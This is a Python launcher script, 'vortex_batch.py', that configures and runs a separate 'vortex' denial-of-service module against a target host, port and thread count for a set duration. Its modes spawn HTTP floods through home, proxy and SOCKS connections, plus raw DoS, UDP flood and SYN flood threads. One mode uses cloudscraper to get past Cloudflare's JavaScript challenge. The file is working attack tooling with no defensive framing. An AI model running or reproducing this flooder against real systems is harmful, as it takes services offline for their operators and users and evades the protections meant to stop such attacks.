#!/usr/bin/env python3
"""
vortex_batch.py
Usage: python3 vortex_batch.py <mode> <target> <port> <threads> <duration> [proxyfile]
Modes: 0=home 1=proxy 2=socks 3=js 4=rawdos 5=udp 6=syn
Exits cleanly after duration (SIGALRM / timer).
"""
import os, sys, socket, threading, time, random, signal, ssl

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import vortex  # original module; we patch its globals

def main():
    if len(sys.argv) < 6:
        print("usage: vortex_batch.py <mode> <target> <port> <threads> <duration> [proxyfile]")
        sys.exit(2)

    mode       = str(sys.argv[1])
    target     = sys.argv[2]
    port       = int(sys.argv[3])
    threads    = int(sys.argv[4])
    duration   = float(sys.argv[5])
    proxyfile  = sys.argv[6] if len(sys.argv) > 6 else None

    # ---- patch module globals ----
    vortex.url_main = target
    vortex.url = target if target.startswith("http") else "http://" + target
    host = vortex.url.replace("http://", "").replace("https://", "").split("/")[0].split(":")[0]
    vortex.host_url = host
    vortex.host_ip  = socket.gethostbyname(host)
    vortex.port     = port
    vortex.threads  = threads
    vortex.method_attack = "2"
    vortex.multiple = 100
    vortex.req_code = 0
    vortex.error    = 0
    vortex.choice_mode = mode
    vortex.method_pass_cf = "1"

    # proxies
    if proxyfile and os.path.exists(proxyfile):
        with open(proxyfile) as f:
            vortex.proxies = [ln.strip() for ln in f if ln.strip()]
    else:
        vortex.proxies = []

    # JS bypass v1 requires cookie — best-effort
    if mode == "3":
        try:
            import cloudscraper
            cookie, user = cloudscraper.get_cookie_string(vortex.url)
            vortex.cookie = cookie
            vortex.user   = user
        except Exception as e:
            print(f"[!] cloudscraper failed: {e}")

    print(f"[vortex_batch] mode={mode} target={vortex.url} port={port} threads={threads} dur={duration}s")
    print(f"[vortex_batch] proxies={len(vortex.proxies)}")

    # ---- schedule stop ----
    def stopper():
        time.sleep(duration)
        print("\n[vortex_batch] duration elapsed, exiting")
        os._exit(0)
    threading.Thread(target=stopper, daemon=True).start()

    # ---- spawn threads per chosen mode ----
    try:
        if mode == "0":
            for x in range(threads):
                vortex.Home(x + 1).start()
        elif mode == "1":
            for x in range(threads):
                vortex.Proxy(x + 1).start()
        elif mode == "2":
            for x in range(threads):
                vortex.Socks(x + 1).start()
        elif mode == "3":
            for x in range(threads):
                vortex.JSv1(x + 1).start()
        elif mode == "4":
            for x in range(threads):
                vortex.raw_dos(x + 1).start()
        elif mode == "5":
            for _ in range(threads):
                threading.Thread(target=vortex.udpflood, daemon=True).start()
        elif mode == "6":
            for x in range(threads):
                vortex.synflood(x + 1).start()
        # keep main thread alive
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        os._exit(0)

if __name__ == "__main__":
    main()
